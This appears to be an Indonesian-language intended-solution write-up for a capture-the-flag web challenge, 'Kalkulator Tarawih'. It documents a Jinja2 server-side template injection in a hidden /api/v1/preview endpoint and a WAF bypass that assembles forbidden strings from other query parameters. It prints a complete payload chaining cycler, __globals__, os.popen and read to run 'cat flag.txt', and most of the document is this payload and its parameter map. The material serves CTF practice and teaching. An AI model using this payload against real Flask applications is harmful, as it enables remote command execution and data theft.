# Intended Solve - Kalkulator Tarawih

## Ringkas
- Endpoint rentan (hidden): `/api/v1/preview`
- Sink: `render_template_string(tpl)`
- WAF hanya memeriksa parameter `tpl`, tidak memeriksa parameter query lain.
- Token terlarang di `tpl`: `__`, `.`, `[`, `]`, `os`, `popen`, `read`, `cat`, `flag`, `globals`, `builtins`.
- Syarat tambahan: `len(tpl) >= 220`.

## Inti Bypass
- Hindari token terlarang dalam `tpl` dengan menyusun string sensitif dari parameter lain (`a1`, `a2`, dst).
- Gunakan Jinja `attr(...)` + operator `~`.
- Chain eksekusi:
  - `cycler` -> `__init__` -> `__globals__` -> `get('os')` -> `popen('cat flag.txt')` -> `read()`

## Payload Konsep
```jinja2
{% set g=request|attr('args')|attr('get') %}
{{cycler
|attr(g('a1')~g('a2')~g('a3')~g('a4')~g('a5')~g('a6'))
|attr(g('b1')~g('b2')~g('b3')~g('b4')~g('b5')~g('b6'))
|attr('get')(g('c1')~g('c2'))
|attr(g('d1')~g('d2'))
(g('e1')~g('e2')~g('e3')~g('e4')~g('e5')~g('e6')~g('e7')~g('e8')~g('e9')~g('e10')~g('e11')~g('e12'))
|attr(g('f1')~g('f2'))()}}
```

Nilai parameter pendukung:
- `a1..a6` -> `__init__`
- `b1..b6` -> `__globals__`
- `c1,c2` -> `os`
- `d1,d2` -> `popen`
- `e1..e12` -> `cat flag.txt`
- `f1,f2` -> `read`

## Validasi Lokal
Jalankan `python3 solve/solve.py` setelah service aktif di port 329.
